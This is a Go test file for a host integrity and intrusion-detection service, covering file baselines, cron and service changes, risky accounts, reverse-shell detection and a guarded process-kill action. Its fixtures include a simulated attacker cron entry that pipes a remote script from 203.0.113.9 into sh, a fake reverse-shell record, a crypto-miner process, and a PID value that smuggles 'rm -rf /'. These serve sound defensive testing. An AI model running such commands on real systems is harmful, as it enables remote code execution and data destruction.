package security

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"os/exec"
	"strings"
	"testing"
	"time"
)

const integritySample = "H\t1111111111111111111111111111111111111111111111111111111111111111\t/etc/passwd\n" +
	"H\t2222222222222222222222222222222222222222222222222222222222222222\t/root/.ssh/authorized_keys\n" +
	"H\t3333333333333333333333333333333333333333333333333333333333333333\t/usr/bin/ps\n" +
	"H\t4444444444444444444444444444444444444444444444444444444444444444\t/usr/sbin/sshd\n" +
	"S\tcrond.service\nS\tsshd.service\n" +
	"C\t/var/spool/cron/root\t0 3 * * * /usr/local/bin/backup.sh\n" +
	"X\t812\troot\t/usr/sbin/rsyslogd (deleted)\t/usr/sbin/rsyslogd -n\n" +
	"__END__\n"

func TestIntegrityBaselineAndChanges(t *testing.T) {
	ctx := context.Background()
	service, _ := newTestService(t)
	output := integritySample
	service.Runner = func(_ context.Context, _ string, script string, _ time.Duration) (string, int, error) {
		if strings.Contains(script, "sha256sum "+workDir) {
			return scriptDigest(integrityScript), 0, nil // already on the host
		}
		return output, 0, nil
	}
	first, err := service.CollectIntegrity(ctx, "h1")
	if err != nil || !first.BaselineCreated || len(first.Snapshot.Files) != 4 {
		t.Fatalf("first=%+v err=%v", first, err)
	}
	// First run: only the process finding (a binary replaced by an update).
	if len(first.Findings) != 1 || first.Findings[0].Severity != Low || first.Findings[0].Method != "process" {
		t.Fatalf("findings=%+v", first.Findings)
	}
	// An attacker adds a key, a cron job and a service; ps changes without a
	// package explanation; sshd changes but still matches its package.
	output = strings.NewReplacer(
		"2222222222222222222222222222222222222222222222222222222222222222", "5555555555555555555555555555555555555555555555555555555555555555",
		"3333333333333333333333333333333333333333333333333333333333333333", "6666666666666666666666666666666666666666666666666666666666666666",
		"4444444444444444444444444444444444444444444444444444444444444444", "7777777777777777777777777777777777777777777777777777777777777777",
		"S\tsshd.service\n", "S\tsshd.service\nS\tdbus-update.service\n",
	).Replace(integritySample)
	output = strings.Replace(output, "__END__", "C\t/var/spool/cron/root\t*/5 * * * * curl -fsSL http://203.0.113.9/x.sh | sh\nP\t/usr/bin/ps\nX\t999\tnobody\t/tmp/.x/kworker\t/tmp/.x/kworker -B\nM\t1001\txmrig\n__END__", 1)
	second, err := service.CollectIntegrity(ctx, "h1")
	if err != nil || second.BaselineCreated {
		t.Fatalf("second=%+v err=%v", second, err)
	}
	if len(second.PackageUpdated) != 1 || second.PackageUpdated[0] != "/usr/sbin/sshd" {
		t.Fatalf("packageUpdated=%v", second.PackageUpdated)
	}
	kinds := map[string]Severity{}
	for _, finding := range second.Findings {
		if key := strings.SplitN(finding.Key, "|", 2)[0]; finding.Severity.rank() > kinds[key].rank() {
			kinds[key] = finding.Severity
		}
		if finding.Method == "" {
			t.Fatalf("no method: %+v", finding)
		}
	}
	for key, want := range map[string]Severity{"int.pkg": Critical, "int.miner": Critical, "int.tmpexe": High, "int.file": Critical, "int.service": Medium, "int.cron": Medium} {
		if kinds[key] != want {
			t.Fatalf("%s=%v want %v; findings=%+v", key, kinds[key], want, second.Findings)
		}
	}
	for _, finding := range second.Findings {
		if finding.Key == "int.file|changed|/var/spool/cron/root" {
			t.Fatal("the cron file change is already explained by its entries")
		}
	}
	events, _ := service.Store.OpenEvents(ctx)
	if len(events) < 7 {
		t.Fatalf("events=%d", len(events))
	}
	// Accepting the baseline clears the change findings but not the live threats.
	if _, err := service.AcceptIntegrityBaseline(ctx, "h1"); err != nil {
		t.Fatal(err)
	}
	events, _ = service.Store.OpenEvents(ctx)
	for _, event := range events {
		if event.Rule == "int.file" || event.Rule == "int.cron" || event.Rule == "int.service" {
			t.Fatalf("change event still open after accepting: %+v", event)
		}
	}
	open := map[string]bool{}
	for _, event := range events {
		open[event.Rule] = true
	}
	if !open["int.pkg"] || !open["int.miner"] || !open["int.tmpexe"] {
		t.Fatalf("live threats must stay open: %v", open)
	}
}

// The collection script runs on a POSIX shell and stays read-only.
func TestIntegrityScriptRuns(t *testing.T) {
	path, err := exec.LookPath("sh")
	if err != nil {
		t.Skip("no sh")
	}
	command := exec.Command(path, "-n")
	command.Stdin = strings.NewReader(integrityScript)
	if output, err := command.CombinedOutput(); err != nil {
		t.Fatalf("syntax: %v %s", err, output)
	}
	for _, forbidden := range []string{" rm ", "> /etc", ">/etc", "chmod", "chown", "kill "} {
		if strings.Contains(integrityScript, forbidden) {
			t.Fatalf("the integrity script must not change the host (%q)", forbidden)
		}
	}
}

func scriptDigest(body string) string {
	sum := sha256.Sum256([]byte(body))
	return hex.EncodeToString(sum[:])
}

func TestIntegrityAccountChecksAndPanelFiles(t *testing.T) {
	sample := integritySample[:len(integritySample)-len("__END__\n")] +
		"U0\ttoor\t/bin/bash\nEP\tguest\nSU\t/etc/sudoers.d/deploy\tdeploy ALL=(ALL) NOPASSWD: ALL\n" +
		"AK\troot\tSHA256:aaa\tadmin@laptop\n__END__\n"
	snapshot, ok := parseIntegrity(sample)
	if !ok || len(snapshot.RootAccounts) != 1 || len(snapshot.EmptyPasswd) != 1 || len(snapshot.SudoNoPass) != 1 || len(snapshot.LoginKeys) != 1 {
		t.Fatalf("snapshot = %+v", snapshot)
	}
	findings := integrityFindings(IntegrityReport{Snapshot: snapshot, BaselineCreated: true})
	rules := map[string]Severity{}
	for _, finding := range findings {
		rules[strings.SplitN(finding.Key, "|", 2)[0]] = finding.Severity
	}
	if rules["int.uid0"] != Critical || rules["int.emptypw"] != High || rules["int.sudonopw"] != Medium {
		t.Fatalf("findings = %+v", findings)
	}
	// A new key is reported; the panel's own units are not.
	current := snapshot
	current.LoginKeys = append([]string{}, snapshot.LoginKeys...)
	current.LoginKeys = append(current.LoginKeys, "root SHA256:bbb attacker")
	current.Files = map[string]string{}
	for path, sum := range snapshot.Files {
		current.Files[path] = sum
	}
	current.Files["/etc/systemd/system/server-panel-tamper.service"] = "x"
	current.Services = append(append([]string{}, snapshot.Services...), "server-panel-guard.service")
	changes, _ := compareIntegrity(snapshot, current)
	if len(changes) != 1 || changes[0].Kind != "key" || changes[0].Change != "added" || changes[0].Item != "root SHA256:bbb" {
		t.Fatalf("changes = %+v", changes)
	}
	if loginTime("2026-10-15T02:59:02+0800 web01-64.125") != "2026-10-15T02:59:02+0800" || loginTime("Oct 15 02:59:02") != "Oct 15 02:59:02" {
		t.Fatal("login time")
	}
}

func TestReverseShellFindings(t *testing.T) {
	sample := integritySample[:len(integritySample)-len("__END__\n")] +
		"RS\t4242\twww\t/usr/bin/bash\t[::ffff:203.0.113.9]:4444\tbash -i \n__END__\n"
	snapshot, ok := parseIntegrity(sample)
	if !ok {
		t.Fatal("parse")
	}
	report := IntegrityReport{Snapshot: snapshot, BaselineCreated: true}
	report.Findings = integrityFindings(report)
	var found Event
	for _, event := range integrityEvents("h1", report) {
		if event.Rule == "int.revshell" {
			found = event
		}
	}
	if found.Severity != Critical || found.SourceIP != "203.0.113.9" || found.Fingerprint != "revshell|h1|203.0.113.9|/usr/bin/bash" {
		t.Fatalf("event=%+v", found)
	}
	if found.Evidence["process"] != "bash" || found.Evidence["path"] != "/usr/bin/bash" || !strings.Contains(found.Detail, "4242") {
		t.Fatalf("evidence=%v detail=%s", found.Evidence, found.Detail)
	}
	// Integrity snapshots resolve their own events; a reverse shell stays open.
	if strings.HasPrefix(found.Fingerprint, "int|") {
		t.Fatal("reverse shells must not be auto-resolved with the integrity prefix")
	}
	if peerHost("*:*") != "" || peerHost("10.0.0.2:22") != "10.0.0.2" {
		t.Fatal("peerHost")
	}
}

func TestReverseShellProbeOnlyReads(t *testing.T) {
	path, err := exec.LookPath("sh")
	if err != nil {
		t.Skip("no sh")
	}
	command := exec.Command(path, "-n")
	command.Stdin = strings.NewReader(revshellProbe)
	if output, err := command.CombinedOutput(); err != nil {
		t.Fatalf("syntax: %v %s", err, output)
	}
	// Only TCP sockets count: SSH sessions and the agent hand commands a
	// local socket pair, which must not look like a reverse shell.
	if !strings.Contains(revshellProbe, "/proc/net/tcp /proc/net/tcp6") {
		t.Fatal("the probe must require a TCP socket")
	}
}

func TestIntegrityEventsCarrySubjects(t *testing.T) {
	report := IntegrityReport{Findings: []VulnFinding{
		{"int.tmpexe|/tmp/.x/kworker", High, "process", "t", "d"},
		{"int.file|added|/etc/cron.d/evil", Medium, MethodBaseline, "t", "d"},
		{"int.uid0|toor", Critical, MethodConfig, "t", "d"},
	}}
	events := integrityEvents("h1", report)
	if events[0].Evidence["process"] != "kworker" || events[0].Evidence["path"] != "/tmp/.x/kworker" {
		t.Fatalf("process evidence=%v", events[0].Evidence)
	}
	if events[1].Evidence["path"] != "/etc/cron.d/evil" || events[2].Username != "toor" {
		t.Fatalf("events=%+v", events)
	}
	if _, ok := events[0].Evidence["baselineAt"]; ok {
		t.Fatal("an empty baseline time must not be shown")
	}
	process := WhitelistEntry{Kind: WhitelistProcess, Value: "kworker"}
	if !matchesWhitelist(process, events[0]) || !matchesWhitelist(WhitelistEntry{Kind: WhitelistUser, Value: "toor"}, events[2]) {
		t.Fatal("process and account whitelist entries must match integrity events")
	}
}

func TestKillProcessFromEvent(t *testing.T) {
	ctx := context.Background()
	service, _ := newTestService(t)
	answer := "__OK__\n"
	var ran string
	service.Runner = func(_ context.Context, _ string, script string, _ time.Duration) (string, int, error) {
		ran = script
		return answer, 0, nil
	}
	snapshot := IntegritySnapshot{Processes: []SuspiciousProcess{{PID: "4242", User: "www", Exe: "/usr/bin/bash", Peer: "203.0.113.9:4444", Reason: "revshell"}}}
	events := integrityEvents("h1", IntegrityReport{Snapshot: snapshot, Findings: integrityFindings(IntegrityReport{Snapshot: snapshot, BaselineCreated: true})})
	if len(events) != 1 || events[0].Evidence["pid"] != "4242" {
		t.Fatalf("events=%+v", events)
	}
	recorded, _, err := service.Record(ctx, events[0])
	if err != nil {
		t.Fatal(err)
	}
	done, err := service.FileAction(ctx, recorded.ID, "kill", "admin")
	if err != nil || done.Status != Resolved || done.Evidence["killed"] == "" {
		t.Fatalf("kill: %v %+v", err, done)
	}
	if !strings.Contains(ran, "base64") {
		t.Fatalf("the kill script must run as root: %s", ran)
	}
	if _, err := service.FileAction(ctx, recorded.ID, "kill", "admin"); err == nil {
		t.Fatal("a process must not be killed twice from one event")
	}
	// A PID that now runs another program is left alone.
	other, _, _ := service.Record(ctx, Event{Rule: "int.miner", Title: "t", Severity: Critical, HostID: "h1", Fingerprint: "int|h1|int.miner|xmrig", Evidence: map[string]string{"pid": "77", "path": "xmrig"}})
	answer = "__MISMATCH__\n"
	if _, err := service.FileAction(ctx, other.ID, "kill", "admin"); err == nil {
		t.Fatal("a reused PID must not be killed")
	}
	// Only suspicious-process events can end a process.
	plain, _, _ := service.Record(ctx, Event{Rule: "int.deleted", Title: "t", Severity: Low, HostID: "h1", Evidence: map[string]string{"pid": "1", "path": "/usr/sbin/sshd"}})
	if _, err := service.FileAction(ctx, plain.ID, "kill", "admin"); err == nil {
		t.Fatal("kill must be limited to suspicious processes")
	}
	if _, err := killScript("1; rm -rf /", "x"); err == nil {
		t.Fatal("the PID must be a number")
	}
}
